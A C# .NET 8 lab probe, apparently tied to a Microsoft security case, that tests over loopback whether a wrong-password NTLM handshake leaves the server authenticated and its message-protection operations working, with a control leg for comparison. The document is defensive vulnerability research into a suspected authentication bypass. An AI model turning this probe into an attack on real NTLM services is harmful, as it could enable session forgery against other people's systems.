// R24-C1 (MSRC VULN-306787 / Case 221244) — Wrap/Unwrap residue probe.
// Lab only, loopback only, test accounts only. No production service,
// no real credential: the "wrong password" below is a deliberately
// incorrect password for the runner's own local account, used only to
// reproduce the already-proven failed NTLM handshake.
//
// Question: after a wrong-password NTLM handshake ends with the server
// reporting UnknownCredentials yet IsAuthenticated=True, do the
// server-side message-protection operations actually work (a forged
// session), or do they all fail/throw?
// Prediction (static, unproven live): every Wrap/Unwrap/UnwrapInPlace
// gates on !IsAuthenticated (passes, flag is true) but the Windows PAL
// works on a disposed security context, so GenericFailure /
// ObjectDisposedException / InvalidToken / MessageAltered — NOT Completed.
//
// API NOTE (.NET 8, verified against Microsoft Learn):
// NegotiateAuthentication exposes ONLY GetOutgoingBlob, Wrap, Unwrap
// and UnwrapInPlace. There are NO ComputeIntegrityCheck /
// VerifyIntegrityCheck methods on this class in .NET 8. The integrity
// (MIC) operations ARE Wrap(encrypt:false) — which signs — and Unwrap
// of signed bytes — which verifies the signature. So this probe covers
// the MIC question exactly that way: server Wrap(encrypt:false) is the
// ComputeIntegrityCheck leg, and server Unwrap of the client's signed
// bytes is the VerifyIntegrityCheck leg (the decisive cross-check).
// Wrap/Unwrap take an IBufferWriter<byte> output and return the status;
// UnwrapInPlace returns the status with out offset/count/wasEncrypted.
//
// RUN-#3 LESSON: after the failed handshake the security context is
// disposed, and reading .Package throws an unhandled
// ObjectDisposedException (SafeDeleteSslContext, QueryContextAttributes)
// that killed the whole run before the probes. So this file NEVER reads
// .Package (or any other context-touching property) after a failed
// handshake, and every leg is isolated in its own try/catch so one
// throw can never kill the run or skip the control leg.
//
// Verdict rule: SESSION-FORGERY = YES only if even one server
// post-failure operation returns Completed/true on attacker input;
// if all throw or return an error status, SESSION-FORGERY = NO.
using System.Buffers;
using System.Net;
using System.Net.Security;
using System.Text;

static class Log
{
    public static void Line(string s) { Console.WriteLine(s); Console.Out.Flush(); }
}

class Program
{
    static bool _anyCompleted;
    static bool _controlOk = true;

    static int Main()
    {
        Log.Line("R24-WRAP-START utc=" + DateTime.UtcNow.ToString("o"));
        Log.Line("machine=" + Environment.MachineName + " user=" + Environment.UserName + " domain=" + Environment.UserDomainName);
        Log.Line("os=" + Environment.OSVersion + " runtime=" + Environment.Version);
        Log.Line("API-NOTE .NET8 NegotiateAuthentication has no Compute/VerifyIntegrityCheck; MIC legs use Wrap(encrypt:false)/Unwrap(signed)");

        // ---- Leg A: failed handshake (wrong password) ----
        Log.Line("LEG-A-START wrong-password NTLM handshake");
        var wrongCred = new NetworkCredential(Environment.UserName, "WrongPassword123!", Environment.UserDomainName);
        var (clientA, serverA) = Handshake(wrongCred, "LEG-A");
        bool reproduced = false;
        if (serverA != null)
        {
            try
            {
                // NOTE: do NOT read .Package here — on the disposed post-
                // failure context it throws ObjectDisposedException (run #3).
                Log.Line($"LEG-A server IsAuthenticated={serverA.IsAuthenticated} IsEncrypted={serverA.IsEncrypted} IsSigned={serverA.IsSigned} IsServer={serverA.IsServer}");
                Log.Line($"LEG-A client IsAuthenticated={clientA?.IsAuthenticated}");
                reproduced = serverA.IsAuthenticated;
            }
            catch (Exception ex) { Log.Line("LEG-A server property read THROW " + ex.GetType().FullName + ": " + ex.Message); }
            Log.Line("LEG-A reproduced(IsAuthenticated=True)=" + reproduced);
        }
        else Log.Line("LEG-A server=null (handshake object creation failed)");

        if (serverA != null && clientA != null && reproduced)
        {
            try { ProbeFailedServer(serverA, clientA); }
            catch (Exception ex) { Log.Line("LEG-A-PROBE-ERROR unhandled " + ex.GetType().FullName + ": " + ex.Message); }
        }
        else
        {
            Log.Line("LEG-A-SKIP post-failure probes not run: handshake did not reproduce");
        }

        // ---- Leg B (control): successful handshake, default credentials ----
        // Always runs, whatever happened in Leg A.
        Log.Line("LEG-B-START control handshake (default credentials)");
        try
        {
            var (clientB, serverB) = Handshake((NetworkCredential)CredentialCache.DefaultNetworkCredentials, "LEG-B");
            if (serverB != null && clientB != null)
            {
                Log.Line($"LEG-B server IsAuthenticated={serverB.IsAuthenticated} client IsAuthenticated={clientB.IsAuthenticated}");
                if (!serverB.IsAuthenticated || !clientB.IsAuthenticated) { Log.Line("LEG-B-CONTROL-FAIL handshake did not authenticate"); _controlOk = false; }
                else ProbeControl(serverB, clientB);
            }
            else { Log.Line("LEG-B-CONTROL-FAIL handshake objects null"); _controlOk = false; }
        }
        catch (Exception ex) { Log.Line("LEG-B-CONTROL-FAIL unhandled " + ex.GetType().FullName + ": " + ex.Message); _controlOk = false; }

        Log.Line("CONTROL-OK=" + _controlOk);
        Log.Line("ANY-POST-FAILURE-COMPLETED=" + _anyCompleted);
        if (!_controlOk) Log.Line("VERDICT=INCONCLUSIVE control leg failed, a negative result in Leg A is not meaningful");
        else if (_anyCompleted) Log.Line("VERDICT SESSION-FORGERY = YES");
        else Log.Line("VERDICT SESSION-FORGERY = NO");
        Log.Line("R24-WRAP-END");
        return _controlOk ? 0 : 2;
    }

    static (NegotiateAuthentication?, NegotiateAuthentication?) Handshake(NetworkCredential cred, string tag)
    {
        NegotiateAuthentication? client = null;
        NegotiateAuthentication? server = null;
        try
        {
            client = new NegotiateAuthentication(new NegotiateAuthenticationClientOptions
            {
                Package = "NTLM",
                Credential = cred,
                TargetName = "HOST/localhost",
                RequiredProtectionLevel = ProtectionLevel.EncryptAndSign,
            });
            server = new NegotiateAuthentication(new NegotiateAuthenticationServerOptions
            {
                Package = "NTLM",
                Credential = (NetworkCredential)CredentialCache.DefaultNetworkCredentials,
                RequiredProtectionLevel = ProtectionLevel.EncryptAndSign,
            });
        }
        catch (Exception ex) { Log.Line(tag + " ctor THROW " + ex.GetType().FullName + ": " + ex.Message); return (null, null); }

        byte[]? token = null;
        var lastClient = NegotiateAuthenticationStatusCode.ContinueNeeded;
        var lastServer = NegotiateAuthenticationStatusCode.ContinueNeeded;
        for (int round = 0; round < 10; round++)
        {
            bool clientDone = false;
            try
            {
                token = client.GetOutgoingBlob(token, out lastClient);
                clientDone = lastClient != NegotiateAuthenticationStatusCode.ContinueNeeded;
                Log.Line($"{tag} round={round} client GetOutgoingBlob status={lastClient} IsAuthenticated={client.IsAuthenticated} tokenLen={(token == null ? -1 : token.Length)}");
            }
            catch (Exception ex) { Log.Line($"{tag} round={round} client GetOutgoingBlob THROW {ex.GetType().FullName}: {ex.Message} IsAuthenticated={client.IsAuthenticated}"); break; }
            // ALWAYS feed the client's token — including its final one —
            // to the server before stopping: the server's verdict is
            // produced by processing that token. (Run #2 bug: breaking on
            // client Completed first starved the server of its final token.)
            if (token != null)
            {
                try
                {
                    token = server.GetOutgoingBlob(token, out lastServer);
                    Log.Line($"{tag} round={round} server GetOutgoingBlob status={lastServer} IsAuthenticated={server.IsAuthenticated} tokenLen={(token == null ? -1 : token.Length)}");
                }
                catch (Exception ex) { Log.Line($"{tag} round={round} server GetOutgoingBlob THROW {ex.GetType().FullName}: {ex.Message} IsAuthenticated={server.IsAuthenticated}"); break; }
                if (lastServer != NegotiateAuthenticationStatusCode.ContinueNeeded) break;
            }
            if (clientDone) break;
            if (token == null) { Log.Line(tag + " round=" + round + " server returned null token, stopping"); break; }
        }
        Log.Line($"{tag} final clientStatus={lastClient} serverStatus={lastServer} server.IsAuthenticated={server.IsAuthenticated} client.IsAuthenticated={client.IsAuthenticated}");
        return (client, server);
    }

    static void ProbeFailedServer(NegotiateAuthentication server, NegotiateAuthentication client)
    {
        Log.Line("LEG-A-PROBE-START server post-failure message-protection ops");
        byte[] plain = Encoding.UTF8.GetBytes("R24-WRAP-TEST");
        byte[] dummy = new byte[] { 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16 };

        byte[]? clientWrapped = TryClientWrap(client, plain, false, "LEG-A client Wrap(plain,encrypt=false) [signed/MIC]");
        byte[]? clientWrappedEnc = TryClientWrap(client, plain, true, "LEG-A client Wrap(plain,encrypt=true)");
        byte[]? clientSigned = clientWrapped;

        TryWrap(server, plain, false, "LEG-A server Wrap(plain,encrypt=false) [sign-only]");
        TryWrap(server, plain, true, "LEG-A server Wrap(plain,encrypt=true)");
        TryWrap(server, plain, false, "LEG-A server ComputeIntegrityCheck-equivalent Wrap(plain,encrypt=false)");
        byte[] unwrapInput = clientWrappedEnc ?? clientWrapped ?? dummy;
        Log.Line("LEG-A Unwrap input source=" + (clientWrappedEnc != null ? "client-Wrap(encrypt=true)" : clientWrapped != null ? "client-Wrap(encrypt=false)" : "dummy (client Wrap produced nothing)"));
        TryUnwrap(server, unwrapInput, "LEG-A server Unwrap(client-Wrap)");
        TryUnwrap(server, dummy, "LEG-A server Unwrap(dummy)");
        TryUnwrapInPlace(server, (byte[])unwrapInput.Clone(), "LEG-A server UnwrapInPlace(client-Wrap)");
        TryUnwrapInPlace(server, (byte[])dummy.Clone(), "LEG-A server UnwrapInPlace(dummy)");
        byte[] micInput = clientSigned ?? dummy;
        Log.Line("LEG-A VerifyIntegrityCheck-equivalent MIC source=" + (clientSigned != null ? "client-signed-bytes" : "dummy (client produced no signed bytes)"));
        try
        {
            var w = new ArrayBufferWriter<byte>();
            var st = server.Unwrap(micInput, w, out bool wasEnc);
            var r = w.WrittenSpan.ToArray();
            Log.Line($"LEG-A server VerifyIntegrityCheck-equivalent Unwrap(client-signed) status={st} wasEncrypted={wasEnc} len={r.Length} text={(r.Length > 0 ? Encoding.UTF8.GetString(r) : "<empty>")}" + (st == NegotiateAuthenticationStatusCode.Completed ? " COMPLETED" : ""));
            if (st == NegotiateAuthenticationStatusCode.Completed) _anyCompleted = true;
        }
        catch (Exception ex) { Log.Line("LEG-A server VerifyIntegrityCheck-equivalent Unwrap(client-signed) THROW " + ex.GetType().FullName + ": " + ex.Message); }
        Log.Line("LEG-A-PROBE-END anyCompleted=" + _anyCompleted);
    }

    static byte[]? TryClientWrap(NegotiateAuthentication client, byte[] input, bool encrypt, string label)
    {
        try { var w = new ArrayBufferWriter<byte>(); var st = client.Wrap(input, w, encrypt, out bool isEnc); var r = w.WrittenSpan.ToArray(); Log.Line(label + " status=" + st + " isEncrypted=" + isEnc + " len=" + r.Length); return st == NegotiateAuthenticationStatusCode.Completed ? r : null; }
        catch (Exception ex) { Log.Line(label + " THROW " + ex.GetType().FullName + ": " + ex.Message); return null; }
    }

    static void TryWrap(NegotiateAuthentication server, byte[] input, bool encrypt, string label)
    {
        try { var w = new ArrayBufferWriter<byte>(); var st = server.Wrap(input, w, encrypt, out bool isEnc); var r = w.WrittenSpan.ToArray(); Log.Line(label + " status=" + st + " isEncrypted=" + isEnc + " len=" + r.Length + (st == NegotiateAuthenticationStatusCode.Completed ? " COMPLETED" : "")); if (st == NegotiateAuthenticationStatusCode.Completed) _anyCompleted = true; }
        catch (Exception ex) { Log.Line(label + " THROW " + ex.GetType().FullName + ": " + ex.Message); }
    }

    static void TryUnwrap(NegotiateAuthentication server, byte[] input, string label)
    {
        try { var w = new ArrayBufferWriter<byte>(); var st = server.Unwrap(input, w, out bool wasEnc); var r = w.WrittenSpan.ToArray(); Log.Line(label + " status=" + st + " wasEncrypted=" + wasEnc + " len=" + r.Length + (st == NegotiateAuthenticationStatusCode.Completed ? " COMPLETED" : "")); if (st == NegotiateAuthenticationStatusCode.Completed) _anyCompleted = true; }
        catch (Exception ex) { Log.Line(label + " THROW " + ex.GetType().FullName + ": " + ex.Message); }
    }

    static void TryUnwrapInPlace(NegotiateAuthentication server, byte[] input, string label)
    {
        try { var st = server.UnwrapInPlace(input, out int off, out int cnt, out bool wasEnc); Log.Line(label + $" status={st} wasEncrypted={wasEnc} offset={off} count={cnt}" + (st == NegotiateAuthenticationStatusCode.Completed ? " COMPLETED" : "")); if (st == NegotiateAuthenticationStatusCode.Completed) _anyCompleted = true; }
        catch (Exception ex) { Log.Line(label + " THROW " + ex.GetType().FullName + ": " + ex.Message); }
    }

    static void ProbeControl(NegotiateAuthentication server, NegotiateAuthentication client)
    {
        Log.Line("LEG-B-PROBE-START control round-trip (must be Completed/true)");
        byte[] plain = Encoding.UTF8.GetBytes("R24-CONTROL-TEST");
        try
        {
            var w1 = new ArrayBufferWriter<byte>();
            var st1 = client.Wrap(plain, w1, true, out bool isEnc);
            var wrapped = w1.WrittenSpan.ToArray();
            Log.Line("LEG-B client Wrap(encrypt=true) status=" + st1 + " isEncrypted=" + isEnc + " len=" + wrapped.Length);
            if (st1 != NegotiateAuthenticationStatusCode.Completed) { Log.Line("LEG-B-CONTROL-FAIL client Wrap"); _controlOk = false; return; }
            var w2 = new ArrayBufferWriter<byte>();
            var st2 = server.Unwrap(wrapped, w2, out bool wasEnc);
            var unwrapped = w2.WrittenSpan.ToArray();
            Log.Line("LEG-B server Unwrap status=" + st2 + " wasEncrypted=" + wasEnc + " text=" + (unwrapped.Length == 0 ? "<empty>" : Encoding.UTF8.GetString(unwrapped)));
            if (st2 != NegotiateAuthenticationStatusCode.Completed || !unwrapped.SequenceEqual(plain)) { Log.Line("LEG-B-CONTROL-FAIL server Unwrap round-trip"); _controlOk = false; return; }
            var w3 = new ArrayBufferWriter<byte>();
            var st3 = client.Wrap(plain, w3, false, out _);
            var signed = w3.WrittenSpan.ToArray();
            Log.Line("LEG-B client Wrap(encrypt=false) [sign/MIC] status=" + st3 + " len=" + signed.Length);
            if (st3 != NegotiateAuthenticationStatusCode.Completed) { Log.Line("LEG-B-CONTROL-FAIL client sign"); _controlOk = false; return; }
            var w4 = new ArrayBufferWriter<byte>();
            var st4 = server.Unwrap(signed, w4, out _);
            var verified = w4.WrittenSpan.ToArray();
            Log.Line("LEG-B server Unwrap(signed) [verify MIC] status=" + st4 + " text=" + (verified.Length == 0 ? "<empty>" : Encoding.UTF8.GetString(verified)));
            if (st4 != NegotiateAuthenticationStatusCode.Completed || !verified.SequenceEqual(plain)) { Log.Line("LEG-B-CONTROL-FAIL server verify MIC"); _controlOk = false; return; }
            Log.Line("LEG-B-CONTROL-PASS Wrap/Unwrap/MIC round-trip Completed/true");
        }
        catch (Exception ex) { Log.Line("LEG-B-CONTROL-FAIL THROW " + ex.GetType().FullName + ": " + ex.Message); _controlOk = false; }
    }
}
